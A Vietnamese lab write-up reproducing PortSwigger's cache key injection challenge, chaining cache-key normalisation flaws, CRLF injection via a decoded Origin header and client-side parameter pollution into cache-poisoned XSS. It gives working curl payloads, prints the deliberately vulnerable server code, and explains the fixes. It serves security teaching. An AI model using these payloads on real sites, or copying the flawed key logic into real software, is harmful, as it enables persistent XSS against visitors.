# Lab: Cache key injection (Bản tiếng Việt)

Bản tái hiện white-box cho lab [Cache key injection](https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-cache-key-injection)
(PRACTITIONER) của PortSwigger Web Security Academy.

Bốn lỗ hổng độc lập được nối thành một chuỗi exploit duy nhất, chạy `alert(1)`
trong trình duyệt nạn nhân — nạn nhân chỉ cần ghé trang chủ, không tương tác gì
thêm.

---

## 1. TL;DR — chạy nhanh

```bash
docker compose up --build
# bản lỗ hổng : http://127.0.0.1:6900
# bản vá      : http://127.0.0.1:6901

# terminal khác, chứng minh toàn bộ chuỗi
py tests/verify_cache_key_injection.py     # 55 passed, 0 failed -> RESULT: SOLVED
```

Không cần Docker (nhanh hơn khi đang mò):

```bash
LAB_PORT=6900 py server.py &
LAB_PORT=6901 py secure_server.py &
py tests/verify_cache_key_injection.py
```

Toàn bộ là Python stdlib — không có dependency bên thứ ba, vì đòn tấn công cần
kiểm soát response header chính xác đến từng byte.

---

## 2. Thử thách

Ứng dụng là một front end blog có login, nằm sau một cache tôn trọng
`Cache-Control: max-age`. Trang chủ `/` redirect sang `/login`, trang login
import `/js/localize.js` để set cookie `lang`, và cache key được phơi ra để debug
qua header `Pragma: x-get-cache-key`.

Mục tiêu: khiến trình duyệt nạn nhân chạy `alert(1)`. Nạn nhân ghé `/` khoảng một
lần mỗi phút và không làm gì khác.

`GET /js/localize.js?cors=1` reflect header `Origin` của request. Chỉ vậy thì
chưa đủ — giá trị reflect không nằm trong cache key, nên response bị nhiễm độc
chỉ đến được nạn nhân nào gửi kèm đúng header tùy biến đó. Phải kết hợp bốn điểm
yếu riêng biệt mới biến nó thành XSS tự phát tán.

---

## 3. Giải từng bước (bám sát solution chính thức)

### Bước 1 — tìm cache oracle

```bash
curl -s -D- -o /dev/null 'http://127.0.0.1:6900/' -H 'Pragma: x-get-cache-key'
```

```
HTTP/1.1 302 Found
X-Cache-Key: /   [effective key: '/']
Location: /login?lang=en
X-Cache: miss
Cache-Control: max-age=60
```

Hậu tố debug `[effective key: ...]` chính là oracle: nó cho biết response được
lưu dưới key nào. Trên instance thật của Academy chỉ có `X-Cache-Key: <url>$$Origin=<origin>`;
hậu tố ở đây tồn tại để cơ chế hiện rõ mà không cần proxy.

### Bước 2 — lỗi 1: `utm_content` bị loại khỏi key

```bash
curl -s -D- -o /dev/null 'http://127.0.0.1:6900/login?lang=en'                 -H 'Pragma: x-get-cache-key' | grep X-Cache-Key
curl -s -D- -o /dev/null 'http://127.0.0.1:6900/login?lang=en?utm_content=abc' -H 'Pragma: x-get-cache-key' | grep X-Cache-Key
```

```
X-Cache-Key: /login?lang=en   [effective key: '/login?lang=en']
X-Cache-Key: /login?lang=en?utm_content=abc   [effective key: '/login?lang=en']
```

Một regex lỗi xóa `?utm_content=...` khỏi key — nhưng ứng dụng vẫn parse phần
query còn lại. Với URL đã có `?`, dấu `?` thứ hai lén đưa tham số không nằm
trong key vào:

```
/login?lang=en?utm_content=z&cors=1&x=1
        ^^^^^^^^^^^^^^^ bị xóa khỏi key
                            ^^^^^^^^^^^^ app vẫn đọc
```

Key hiệu lực: `/login?lang=en&cors=1&x=1`. Kẻ tấn công giờ có thể làm đầy bất kỳ
cache entry nào mà key không hề đổi.

### Bước 3 — lỗi 1b: `$$` cắt cụt key hiệu lực

```bash
curl -s -D- -o /dev/null 'http://127.0.0.1:6900/js/localize.js?lang=en&cors=1&x=1'    -H 'Pragma: x-get-cache-key' | grep X-Cache-Key
curl -s -D- -o /dev/null 'http://127.0.0.1:6900/js/localize.js?lang=en&cors=1&x=1$$zz' -H 'Pragma: x-get-cache-key' | grep X-Cache-Key
```

```
X-Cache-Key: /js/localize.js?lang=en&cors=1&x=1   [effective key: '/js/localize.js?lang=en&cors=1&x=1']
X-Cache-Key: /js/localize.js?lang=en&cors=1&x=1$$zz   [effective key: '/js/localize.js?lang=en&cors=1&x=1']
```

`$$` là separator mà cache dùng trước khi nối thêm `Origin=...`. Key bị cắt tại
đó — rồi được URL-decode. Hai hệ quả:

* kẻ tấn công có thể trỏ tới một entry đã có bằng một URL *khác* (cần thiết để
  đặt payload CRLF lên request line, vì CRLF không được phép nằm trong header
  value);
* `%0d%0a` trong URL sống sót vào key và thành CRLF thật sau khi decode.

### Bước 4 — lỗi 3: CRLF injection qua `Origin` bị decode

```bash
curl -s -D- -o /dev/null 'http://127.0.0.1:6900/js/localize.js?lang=en&cors=1&cb=hdr' \
  -H 'Origin: x%0d%0aContent-Length:%208%0d%0a%0d%0aalert(1)'
```

```
HTTP/1.1 200 OK
Content-Type: application/javascript; charset=utf-8
X-Cache: miss
Cache-Control: max-age=60
Access-Control-Allow-Origin: x
Content-Length: 8

alert(1)
```

Giá trị `Origin` được URL-decode rồi reflect nguyên văn vào
`Access-Control-Allow-Origin`. `%0d%0a` thành CRLF thật, nên kẻ tấn công chèn
được header `Content-Length: 8` và body `alert(1)` — thay thế toàn bộ script thật.

### Bước 5 — lỗi 2: client-side parameter pollution ở trang login

```bash
curl -s 'http://127.0.0.1:6900/login/?lang=en%26cors%3D1%26x%3D1%24%24zz%23' | grep localize
```

```html
<script src='/js/localize.js?lang=en&cors=1&x=1$$zz#&cors=0'></script>
```

`lang` được nội suy vào `src` mà không URL-encode, nên `&` và `#` của nó trở
thành delimiter thật: kẻ tấn công điều khiển tham số của request localize.js, và
`#` khiến browser bỏ luôn `&cors=0` phía sau.

### Bước 6 — ghép lại

**6a. Đầu độc entry localize.js.** Hậu tố `$$zz` không nằm trong key (bước 3) và
`Content-Length` bị chèn thay thế body (bước 4):

```bash
curl -s -o /dev/null 'http://127.0.0.1:6900/js/localize.js?lang=en&cors=1&x=1$$zz' \
  -H 'Origin: x%0d%0aContent-Length:%208%0d%0a%0d%0aalert(1)'

# kiểm chứng: key ĐÃ chuẩn hóa giờ bị nhiễm độc
curl -s 'http://127.0.0.1:6900/js/localize.js?lang=en&cors=1&x=1'
```

```
HTTP/1.1 200 OK
X-Cache: hit
Content-Length: 8

alert(1)
```

**6b. Đầu độc trang chủ.** `utm_content` không nằm trong key (bước 2), nên một
request mà nạn nhân không bao giờ gửi vẫn làm đầy entry cho `/`. Cookie `lang`
cung cấp đích redirect, và ở bản lỗ hổng nó được truyền nguyên văn:

```bash
curl -s -o /dev/null 'http://127.0.0.1:6900/?utm_content=zz' \
  -H 'Cookie: lang=en%26cors%3D1%26x%3D1%24%24zz%23'
```

```
HTTP/1.1 302 Found
Location: /login?lang=en%26cors%3D1%26x%3D1%24%24zz%23
X-Cache: miss
```

**6c. Trở thành nạn nhân.**

```
GET /                       -> 302 (cached) Location: /login?lang=en%26cors...
GET /login?lang=...         -> 302 (cached) Location: /login/?lang=en%26cors%3D1...
GET /login/?lang=...        -> 200  <script src='/js/localize.js?lang=en&cors=1&x=1$$zz#&cors=0'>
GET /js/localize.js?lang=en&cors=1&x=1$$zz
                            -> HIT, Content-Length: 8, body: alert(1)
```

Browser bỏ fragment (`#&cors=0`) trước khi gửi request, nên URL nó fetch chuẩn
hóa về đúng key đã bị đầu độc. `alert(1)` chạy trong trình duyệt nạn nhân — nhiễm
độc hai lớp, không cần nạn nhân làm gì.

Toàn bộ chuỗi được test suite khẳng định:

```
[vulnerable] FULL CHAIN - poison both entries, then be the victim
  [OK]   a) poison response carries alert(1)
  [OK]   b) Location carries the CSPP payload
  [OK]   c) victim's first hop is a redirect
  [OK]   c) browser address drops the fragment
  [OK]   c) script request hits the poisoned entry
  [OK]   c) POISONED SCRIPT BODY IS SERVED
  [OK]   c) second victim is poisoned too
```

---

## 4. White-box: code lỗ hổng

Tất cả nằm trong [`server.py`](server.py).

### Lỗi 1 — chuẩn hóa cache key sai

```python
UTM_RE = re.compile(r"[?&]utm_content=[^&]*")

def cache_key(path_and_query):
    url = UTM_RE.sub("", path_and_query)      # xóa utm_content
    url = urllib.parse.unquote(url)           # decode key ...
    return url.split("$$", 1)[0]              # ... rồi cắt tại $$
```

Ba sai lầm trong bốn dòng: một tham số bị loại khỏi key, key bị decode (nên
`%0d%0a` thành CRLF), và key bị cắt tại separator do client cung cấp.

### Lỗi 2 — sink CSPP

```python
def login_page(raw_lang, host):
    src_lang = raw_lang          # không URL-encode
    ...
    "<script src='/js/localize.js?lang=%s&cors=0'></script>" % src_lang
```

### Lỗi 3 — `Origin` bị decode rồi reflect

```python
if cors == "1" and origin is not None:
    hdrs["Access-Control-Allow-Origin"] = urllib.parse.unquote(origin)
```

và bộ serialize, vốn tôn trọng CRLF lọt vào trong header value:

```python
for k, v in headers.items():
    if "\r\n" in v:                      # CRLF thô lọt qua value
        injected = v
        lines.append("%s: %s" % (k, v.split("\r\n", 1)[0]))
        continue
    lines.append("%s: %s" % (k, v))

if injected is not None:
    return ("\r\n".join(lines) + "\r\n" + injected.split("\r\n", 1)[1]).encode()
```

### Lỗi 4 — thiếu `Vary: origin`

`Origin` không bao giờ nằm trong key và không có header `Vary`, nên một response
bị nhiễm độc được phục vụ cho mọi khách ghé sau đó.

### Bản vá

[`secure_server.py`](secure_server.py) bật `SECURE=1`, tức là:

* key cache đúng nguyên URL nhận được — không xóa tham số, không decode, không
  cắt tại `$$`;
* URL-encode `lang` trước khi đưa vào thuộc tính `src`;
* chỉ reflect `Origin` khớp `^https?://[A-Za-z0-9.\-]+(:\d+)?$` và không decode;
* phát `Vary: origin` trên mọi response cache được.

Script verify chạy đúng bộ test đó trên cả hai bản — 55 check pass, và trên bản
vá mọi bước của chuỗi đều bị chặn.

---

## 5. Cách khắc phục

| # | Điểm yếu | Cách sửa |
|---|----------|----------|
| 1 | `utm_content` bị bỏ khỏi cache key | Key trên **toàn bộ** query string. Tham số marketing có thể bị app bỏ qua, nhưng cache thì không được bỏ qua. |
| 1b | Key bị URL-decode và cắt tại `$$` | Không bao giờ biến đổi key: hash hoặc encode, nhưng đừng chuẩn hóa bằng dữ liệu của người khác. |
| 2 | `lang` nội suy vào `src` không escape | `encodeURIComponent()` cho mọi thành phần URL được nội suy (hoặc dựng URL bằng `URL`/`URLSearchParams`). |
| 3 | `Origin` bị decode rồi reflect | Validate theo allow-list scheme/host nghiêm ngặt; không decode; không reflect input chưa validate vào header. |
| 4 | Thiếu `Vary: origin` | Cache theo `Origin`, hoặc không cache response mà body phụ thuộc request header. |

Phòng thủ nhiều lớp: cache không nên lưu response chứa `Set-Cookie`, và mọi
origin được CORS cho phép nên là entry trong allow-list tường minh thay vì
reflect.

---

## 6. Checklist học tập

- [ ] Vì sao `utm_content` không nằm trong key lại nguy hiểm, dù app không dùng nó?
- [ ] Khác nhau giữa URL client request và cache key hiệu lực là gì?
- [ ] Vì sao `Origin` chèn vào phải viết thường trên HTTP/2?
- [ ] Vì sao fragment `#` trong `src` khiến browser bỏ `&cors=0`?
- [ ] Vì sao dấu `?` thứ hai trong query string không chỉ là chuyện parse?
- [ ] Chỉ đổi một header thì có thể chặn CRLF injection — đó là header nào?

---

*Tái hiện white-box cho bộ [PortSwigger Labs write-ups](../../../README.md). Nguồn: PortSwigger Web Security Academy — [Cache key injection](https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-cache-key-injection).*
